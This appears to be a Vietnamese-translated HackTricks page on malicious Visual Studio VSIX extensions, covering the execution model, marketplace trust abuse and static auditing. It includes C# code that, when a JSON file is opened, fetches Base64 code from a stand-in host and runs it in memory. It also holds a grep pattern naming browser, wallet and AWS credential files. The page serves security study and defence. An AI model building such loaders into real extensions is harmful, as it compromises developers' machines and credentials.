# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Lạm dụng tiện ích mở rộng VSIX của Visual Studio

{{#include ../banners/hacktricks-training.md}}

Một tiện ích mở rộng của Visual Studio có thể biến các thao tác biên tập thông thường thành việc thực thi mã dưới danh tính của người dùng đang đăng nhập. Một VSIX độc hại, nhà phát hành giả mạo hoặc bản cập nhật tiện ích mở rộng bị xâm phạm có thể tiếp cận người dùng thông qua các kênh cài đặt thông thường. Cài đặt bằng lời nhắc của quản trị viên là một quy trình cài đặt có sự chấp thuận, không phải là hành vi leo thang đặc quyền tự động.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Mô hình thực thi

Các tiện ích mở rộng VSSDK kiểu cũ thường thực thi bên trong `devenv.exe`. Mô hình `VisualStudio.Extensibility` mới hơn chủ yếu chạy các tiện ích mở rộng .NET hiện đại ngoài tiến trình: Visual Studio môi giới các lệnh gọi đến một tiến trình `Microsoft.ServiceHub.Host.Extensibility` chuyên dụng, giúp cách ly để giữ IDE ổn định nhưng **không** tạo sandbox ngăn tiện ích mở rộng sử dụng các quyền Windows của người dùng. Tên tệp thực thi chính xác có thể bao gồm hậu tố kiến trúc, chẳng hạn như `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Kích hoạt khi thực hiện các thao tác biên tập thông thường

Thay vì chỉ cung cấp một lệnh trong menu dễ gây chú ý, tiện ích mở rộng có thể triển khai `ITextViewOpenClosedListener`. Callback `TextViewOpenedAsync` của nó được gọi cho các tài liệu phù hợp, trong khi `TextViewExtensionConfiguration.AppliesTo` có thể giới hạn việc kích hoạt ở một loại phổ biến như JSON. Một trình định dạng hoặc trình phân tích mã thực sự vẫn có thể thực hiện chức năng được quảng bá trong khi một hành động thứ hai chạy như tác dụng phụ của việc mở tệp.<sup>[[1]](#references)[[3]](#references)</sup>

Mẫu rút gọn sau đây cho thấy các điểm thực thi quan trọng; để dễ hiểu, mẫu lược bỏ trình định dạng hợp lệ và phần xử lý lỗi.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Trình nạp assembly managed trong bộ nhớ được kích hoạt bởi sự kiện</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Chuỗi này tải văn bản Base64 xuống, giải mã thành byte assembly, nạp nó từ một `MemoryStream` thông qua `AssemblyLoadContext` có thể thu hồi, gọi `EntryPoint` được phản chiếu với tham số rỗng hoặc `string[]`, chờ các entry point bất đồng bộ và dỡ context. Giai đoạn thứ hai không được ghi vào đĩa, mặc dù VSIX và DLL tiện ích mở rộng chính vẫn là các hiện vật trên đĩa. Base64 không cung cấp tính xác thực hay tính bảo mật; việc sử dụng HTTP cũng cho phép kẻ tấn công trên đường truyền thay thế phản hồi.<sup>[[1]](#references)</sup>

Các biến thể vận hành bao gồm chặn mọi ngoại lệ để tính năng được quảng bá vẫn tiếp tục hoạt động khi quá trình staging thất bại, hoặc sử dụng `ITextViewChangedListener` để kích hoạt sau khi có chỉnh sửa. Mã chạy trong tiến trình máy chủ tiện ích mở rộng và có thể sử dụng các API được quản lý, P/Invoke, tệp, thông tin xác thực và tiến trình con mà người dùng đó có thể truy cập.<sup>[[1]](#references)</sup>

Để biết thêm về một bề mặt thực thi dành riêng cho trình soạn thảo có liên quan, dựa trên cơ chế tự động nạp plugin gốc, hãy xem:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Lạm dụng niềm tin vào Marketplace và quá trình phân phối

VSIX có thể được gửi dưới dạng tệp được chia sẻ trực tiếp/lừa đảo, từ Marketplace trên web hoặc qua trình duyệt Marketplace tích hợp của Visual Studio. Cơ chế đăng ký nhà phát hành chủ yếu chỉ áp dụng tính duy nhất và danh sách từ bị dành riêng có thể cho phép tạo danh tính nhà phát hành trông giống có chủ ý; chiếm đoạt một nhà phát hành hoặc tiện ích mở rộng vốn đã được tin cậy còn hiệu quả hơn vì nó thừa hưởng cơ sở người dùng đã cài đặt. Việc cài đặt từ Marketplace gọi Visual Studio Installer và tạm thời đặt VSIX đã tải xuống trong `%LOCALAPPDATA%\Temp`; `payload.vsix` cũng được sử dụng hợp pháp, vì vậy chỉ riêng tên tệp này không phải là dấu hiệu đáng ngờ.<sup>[[1]](#references)</sup>

MDSec không xác định được giao thức URL nào của Visual Studio có thể cài đặt trực tiếp một tiện ích mở rộng. Kẻ vận hành vẫn cần người dùng cài đặt/tin cậy VSIX, hoặc phải xâm phạm đường phân phối của một tiện ích mở rộng hiện có. Gói `AllUsers` được cài đặt trong thư mục cài đặt Visual Studio và có thể yêu cầu nâng quyền, nhưng đây là hành vi cài đặt thông thường có sự chấp thuận, chứ không phải một cách tự động để đạt quyền quản trị viên hoặc SYSTEM.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Kiểm tra tĩnh trên quy mô lớn

Các gói VSIX thường là bộ chứa ZIP, vì vậy quy trình đánh giá Marketplace an toàn có thể liệt kê các gói, giải nén chúng **mà không nạp mã tiện ích mở rộng**, phân tích cú pháp manifest, xác định các bề mặt thực thi và dịch ngược các assembly được quản lý bằng `ilspycmd`. Ưu tiên các assembly do tiện ích mở rộng sở hữu sau khi loại trừ những phần phụ thuộc phổ biến được đóng gói kèm, sau đó đối chiếu các chuỗi liên quan đến kho thông tin xác thực với những cụm hành vi như đọc tệp kết hợp gửi qua mạng, mã hóa kết hợp gửi, tải xuống kết hợp thực thi, truy cập trình quản lý thông tin xác thực kết hợp truy cập mạng, hoặc chụp ảnh màn hình kết hợp gửi đi.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Ngoài ra, hãy kiểm kê các DLL gốc, target MSBuild, tập lệnh, mẫu T4 và payload của trình cài đặt, thay vì cho rằng mọi bề mặt thực thi đều là mã managed. So sánh hành vi đáng ngờ với mục đích được khai báo trong manifest; telemetry và các trình cập nhật hợp pháp có thể giống với hoạt động đánh cắp dữ liệu hoặc dàn dựng payload. Việc chỉ rà soát tĩnh sẽ bỏ sót mã được đóng gói, làm rối, phân giải động và không hoạt động, còn việc chỉ rà soát phiên bản mới nhất sẽ bỏ sót các bản phát hành độc hại trong quá khứ.<sup>[[1]](#references)</sup>

VS Code sử dụng extension host và manifest khác. Để biết về một thư mục chia sẻ có quyền ghi, được dùng để tự động cài đặt tiện ích mở rộng VS Code, xem [Thực thi qua thư mục chia sẻ chứa tiện ích mở rộng VS Code](vscode-extension-abuse.md).

Một cuộc tấn công tải dự án riêng biệt có thể thực thi một [target MSBuild `GetFrameworkPaths` độc hại](visual-studio-project-msbuild-execution.md) mà không cần cài đặt VSIX.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [MDSec - Xem xét lại tiện ích mở rộng Visual Studio](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - Giới thiệu về VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Cấu trúc của gói VSIX](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - Công cụ .NET ilspycmd](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - Chiến dịch Blinder Tunnel nhắm vào cơ sở hạ tầng Iraq](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
